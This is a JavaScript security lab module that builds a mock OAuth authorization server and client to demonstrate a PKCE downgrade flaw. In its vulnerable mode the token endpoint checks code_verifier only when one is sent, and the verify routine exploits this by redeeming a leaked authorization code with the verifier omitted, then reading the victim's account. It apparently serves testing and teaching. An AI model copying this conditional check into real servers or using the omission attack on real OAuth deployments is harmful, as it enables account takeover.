// Reference lab: a public client uses PKCE (S256), and the authorization server stores the
// challenge. Vulnerable: the token endpoint checks code_verifier only when one is sent, so
// a leaked code is redeemable by omitting it. Patched: a code issued with a challenge
// requires a matching verifier. Two servers: the authorization server and the client.
import { createHash, randomBytes, randomUUID } from 'node:crypto';
import { client, json, serve } from './_kit.mjs';

export const meta = { playbook: 'oauth-pkce-downgrade' };
const b64url = (b) => Buffer.from(b).toString('base64url');

export async function start({ patched }) {
  let asUrl;
  const pending = new Map();
  // the client: starts logins with PKCE S256 and finishes them at /callback
  const app = await serve(async (req, res, url) => {
    if (url.pathname === '/login') {
      const verifier = b64url(randomBytes(32));
      const state = randomUUID();
      pending.set(state, verifier);
      const challenge = b64url(createHash('sha256').update(verifier).digest());
      const q = new URLSearchParams({ response_type: 'code', client_id: 'orbit-spa', redirect_uri: `${app.url}/callback`, state, code_challenge: challenge, code_challenge_method: 'S256' });
      res.writeHead(302, { location: `${asUrl}/authorize?${q}` });
      return res.end();
    }
    if (url.pathname === '/callback') {
      const verifier = pending.get(url.searchParams.get('state') ?? '');
      if (!verifier) return json(res, 400, { error: 'bad state' });
      const r = await fetch(`${asUrl}/token`, {
        method: 'POST',
        headers: { 'content-type': 'application/x-www-form-urlencoded' },
        body: new URLSearchParams({ grant_type: 'authorization_code', code: url.searchParams.get('code') ?? '', client_id: 'orbit-spa', redirect_uri: `${app.url}/callback`, code_verifier: verifier }),
      });
      return json(res, r.status === 200 ? 200 : 400, { loggedIn: r.status === 200 });
    }
    return json(res, 404, { error: 'not found' });
  });
  const codes = new Map();
  const tokens = new Map();
  const as = await serve((req, res, url, raw) => {
    const user = /(?:^|;\s*)as_session=(\w+)/.exec(req.headers.cookie ?? '')?.[1];
    if (url.pathname === '/.well-known/oauth-authorization-server')
      return json(res, 200, { authorization_endpoint: '/authorize', token_endpoint: '/token', code_challenge_methods_supported: ['S256', 'plain'] });
    if (url.pathname === '/authorize') {
      const p = url.searchParams;
      if (p.get('client_id') !== 'orbit-spa' || p.get('redirect_uri') !== `${app.url}/callback`) return json(res, 400, { error: 'invalid_request' });
      if (!user) return json(res, 401, { error: 'login_required' });
      const code = randomUUID();
      codes.set(code, { user, challenge: p.get('code_challenge'), method: p.get('code_challenge_method') ?? 'plain' });
      res.writeHead(302, { location: `${p.get('redirect_uri')}?code=${code}&state=${encodeURIComponent(p.get('state') ?? '')}` });
      return res.end();
    }
    if (url.pathname === '/token' && req.method === 'POST') {
      const p = new URLSearchParams(raw);
      const c = codes.get(p.get('code') ?? '');
      if (!c || p.get('client_id') !== 'orbit-spa') return json(res, 400, { error: 'invalid_grant' });
      const v = p.get('code_verifier');
      const needs = patched ? !!c.challenge : !!c.challenge && v !== null && v !== '';
      if (needs) {
        const expected = c.method === 'S256' ? b64url(createHash('sha256').update(v ?? '').digest()) : (v ?? '');
        if (expected !== c.challenge) return json(res, 400, { error: 'invalid_grant', error_description: 'PKCE verification failed' });
      }
      codes.delete(p.get('code'));
      const t = randomUUID();
      tokens.set(t, c.user);
      return json(res, 200, { access_token: t, token_type: 'Bearer' });
    }
    if (url.pathname === '/userinfo') {
      const u = tokens.get(/^Bearer (.+)$/.exec(req.headers.authorization ?? '')?.[1]);
      return u ? json(res, 200, { sub: u, plan: u === 'victim' ? 'VICTIM-ACCOUNT-MARKER' : 'free' }) : json(res, 401, { error: 'invalid_token' });
    }
    return json(res, 404, { error: 'not found' });
  });
  asUrl = as.url;
  return { url: as.url, appUrl: app.url, close: async () => (await as.close(), await app.close()) };
}

export async function verify(base, lab) {
  const as = client(base);
  const app = client(lab.appUrl);
  const victim = { cookie: 'as_session=victim' };
  // the victim's browser: client /login → AS /authorize (with S256 challenge) → Location carries the code
  const flow = async () => {
    const login = await app('GET', '/login');
    const authz = new URL(login.headers.get('location'));
    const r = await as('GET', authz.pathname + authz.search, { headers: victim });
    return new URL(r.headers.get('location'));
  };
  const form = (o) => ({ headers: { 'content-type': 'application/x-www-form-urlencoded' }, body: new URLSearchParams(o).toString() });
  const meta = await as('GET', '/.well-known/oauth-authorization-server');
  // control 1: the legitimate client completes the flow with its verifier
  const legit = await flow();
  const done = await app('GET', legit.pathname + legit.search);
  // control 2: a leaked code with a WRONG verifier is refused
  const leaked1 = await flow();
  const wrong = await as('POST', '/token', form({ grant_type: 'authorization_code', code: leaked1.searchParams.get('code'), client_id: 'orbit-spa', redirect_uri: `${lab.appUrl}/callback`, code_verifier: 'x'.repeat(43) }));
  // the downgrade: the same kind of leaked code, verifier OMITTED
  const leaked2 = await flow();
  const omit = await as('POST', '/token', form({ grant_type: 'authorization_code', code: leaked2.searchParams.get('code'), client_id: 'orbit-spa', redirect_uri: `${lab.appUrl}/callback` }));
  const ui = omit.json?.access_token ? await as('GET', '/userinfo', { token: omit.json.access_token }) : undefined;
  return {
    control: done.json?.loggedIn === true && wrong.status === 400,
    controlEvidence: `methods ${meta.json?.code_challenge_methods_supported}; client flow loggedIn=${done.json?.loggedIn}; wrong verifier ${wrong.status}`,
    ok: omit.status === 200 && ui?.text.includes('VICTIM-ACCOUNT-MARKER') === true,
    evidence: `leaked code, no code_verifier → ${omit.status}${ui ? `; userinfo ${ui.status}` : ''}`,
    steps: ['map-oauth-flow', 'baseline-pkce', 'downgrade-variants', 'confirm-account'],
  };
}
